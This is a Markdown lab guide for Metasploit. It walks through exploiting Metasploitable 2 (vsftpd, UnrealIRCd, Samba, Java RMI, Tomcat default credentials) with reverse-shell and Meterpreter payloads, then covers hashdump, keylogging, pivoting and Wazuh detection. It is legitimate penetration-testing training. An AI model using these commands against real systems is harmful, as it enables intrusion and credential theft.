# 💉 Metasploit — Exploitation Lab

Guide to using the Metasploit Framework for penetration testing in the cybersecurity lab.

---

## Overview

| Property | Value |
|---|---|
| **Tool** | Metasploit Framework |
| **Category** | Exploitation Framework |
| **Installed On** | Kali Linux |
| **Primary Target** | Metasploitable 2 (`192.168.100.40`) |

---

## Getting Started

### Launch Metasploit

```bash
msfconsole
```

### Basic Commands

| Command | Description |
|---|---|
| `help` | Show all commands |
| `search <term>` | Search for modules |
| `use <module>` | Select a module |
| `info` | Show module details |
| `show options` | Display module options |
| `set <option> <value>` | Set an option |
| `run` / `exploit` | Execute the module |
| `back` | Exit current module |
| `sessions` | List active sessions |
| `sessions -i <id>` | Interact with a session |

---

## Lab Exercises

### Exercise 1 — vsftpd 2.3.4 Backdoor

The vsftpd 2.3.4 backdoor is a classic Metasploit exercise:

```bash
msf6> use exploit/unix/ftp/vsftpd_234_backdoor
msf6> set RHOSTS 192.168.100.40
msf6> run
```

**Expected result:** A root shell on Metasploitable 2.

```bash
# In the shell
whoami       # root
id           # uid=0(root)
hostname     # metasploitable
```

---

### Exercise 2 — UnrealIRCd Backdoor

```bash
msf6> use exploit/unix/irc/unreal_ircd_3281_backdoor
msf6> set RHOSTS 192.168.100.40
msf6> set payload cmd/unix/reverse
msf6> set LHOST 192.168.100.10
msf6> run
```

---

### Exercise 3 — Samba Exploitation

```bash
msf6> use exploit/multi/samba/usermap_script
msf6> set RHOSTS 192.168.100.40
msf6> set payload cmd/unix/reverse
msf6> set LHOST 192.168.100.10
msf6> run
```

---

### Exercise 4 — Java RMI Exploitation

```bash
msf6> use exploit/multi/misc/java_rmi_server
msf6> set RHOSTS 192.168.100.40
msf6> set payload java/meterpreter/reverse_tcp
msf6> set LHOST 192.168.100.10
msf6> run
```

---

### Exercise 5 — Apache Tomcat Default Credentials

```bash
msf6> use auxiliary/scanner/http/tomcat_mgr_login
msf6> set RHOSTS 192.168.100.40
msf6> set RPORT 8080
msf6> run
```

Then exploit:

```bash
msf6> use exploit/multi/http/tomcat_mgr_upload
msf6> set RHOSTS 192.168.100.40
msf6> set RPORT 8080
msf6> set HttpUsername tomcat
msf6> set HttpPassword tomcat
msf6> set payload java/meterpreter/reverse_tcp
msf6> set LHOST 192.168.100.10
msf6> run
```

---

### Exercise 6 — PostgreSQL Login Scanner

```bash
msf6> use auxiliary/scanner/postgres/postgres_login
msf6> set RHOSTS 192.168.100.40
msf6> run
```

---

### Exercise 7 — SMB Enumeration (Windows Server)

```bash
msf6> use auxiliary/scanner/smb/smb_enumshares
msf6> set RHOSTS 192.168.100.30
msf6> run

msf6> use auxiliary/scanner/smb/smb_enumusers
msf6> set RHOSTS 192.168.100.30
msf6> run
```

---

## Meterpreter Commands

When you get a Meterpreter session:

| Command | Description |
|---|---|
| `sysinfo` | System information |
| `getuid` | Current user |
| `pwd` | Current directory |
| `ls` | List files |
| `cat <file>` | Read a file |
| `download <file>` | Download a file |
| `upload <file>` | Upload a file |
| `shell` | Drop to OS shell |
| `hashdump` | Dump password hashes |
| `screenshot` | Take a screenshot |
| `keyscan_start` | Start keylogger |
| `keyscan_dump` | Dump keystrokes |
| `background` | Background the session |

---

## Post-Exploitation

### Gather System Information

```bash
meterpreter> sysinfo
meterpreter> getuid
meterpreter> ifconfig
meterpreter> route
```

### Dump Credentials

```bash
meterpreter> hashdump
```

### Pivot Through Network

```bash
meterpreter> run autoroute -s 192.168.100.0/24
meterpreter> background
msf6> use auxiliary/scanner/portscan/tcp
msf6> set RHOSTS 192.168.100.0/24
msf6> run
```

---

## Module Types

| Type | Prefix | Purpose |
|---|---|---|
| **Exploit** | `exploit/` | Deliver payloads to vulnerable targets |
| **Auxiliary** | `auxiliary/` | Scanning, fuzzing, DoS (no payload) |
| **Post** | `post/` | Post-exploitation (after initial access) |
| **Payload** | `payload/` | Code that runs on the target |
| **Encoder** | `encoder/` | Obfuscate payloads |
| **Nop** | `nop/` | NOP sled generators |

---

## Wazuh Detection

Metasploit attacks should generate alerts in Wazuh:

1. Run an exploit against Windows Server
2. Check the Wazuh Dashboard:
   - **Security Events** → Filter by agent
   - Look for **suspicious process creation** alerts
   - Check **MITRE ATT&CK** mapping
   - Review Sysmon events for indicators of compromise

---

## Important Notes

- Only use Metasploit against **lab targets** you own
- Metasploitable 2 is designed to be exploited — most exploits will succeed
- Windows Server exploits depend on patch level and configuration
- Always clean up sessions after testing: `sessions -K`

---

[← Burp Suite](BurpSuite.md) · [Back to README →](../README.md)
